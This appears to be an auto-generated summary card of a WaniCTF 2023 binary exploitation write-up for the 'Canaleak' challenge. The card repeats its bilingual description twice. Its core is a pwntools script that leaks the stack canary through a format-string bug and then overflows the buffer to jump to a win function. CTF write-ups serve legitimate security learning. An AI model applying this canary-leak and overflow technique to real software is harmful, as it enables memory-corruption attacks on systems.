# 06. Canaleak

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9082540AA88101BE`
> Repository: wani-hackase/wanictf2023-writeup
> Original path: pwn/Canaleak/README.md
> Source: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/pwn/Canaleak/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

Canaryはスタックを保護するために与えられたメモリ上のランダムな値である。 この値が変わるとプログラムは異常終了される。 nc canaleak-pwn.wanictf.org 9006 Canary is a random value assigned in memory to protect the stack. When this value changes, the program terminates abnormally.

## Concept

Canaryはスタックを保護するために与えられたメモリ上のランダムな値である。 この値が変わるとプログラムは異常終了される。 nc canaleak-pwn.wanictf.org 9006 Canary is a random value assigned in memory to protect the stack. When this value changes, the program terminates abnormally.

## Objective

Reproduce the documented solution for 06. Canaleak and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1

## Tools

netcat, pwntools, gdb

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```text
from pwn import *

win=p64(0x401245)

pc = process('./a.out')
print(pc.recvuntil(': '))
pc.sendline(b"%9$p")
canary=int(pc.recvuntil(b"\n")[:-1],16)
log.info('Canary : '+hex(canary))
pc.sendline(b'A'*24+p64(canary)+p64(0)+win)
#gdb.attach(pc,'b *0x4012e8')
pc.sendline(b'YES')
pc.interactive()
```

## Source

- Repository: `wani-hackase/wanictf2023-writeup`
- Path: `pwn/Canaleak/README.md`
- Commit: `39978054d5e1d7682d79daf8da2ffa1b2cf059cb`
- URL: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/pwn/Canaleak/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
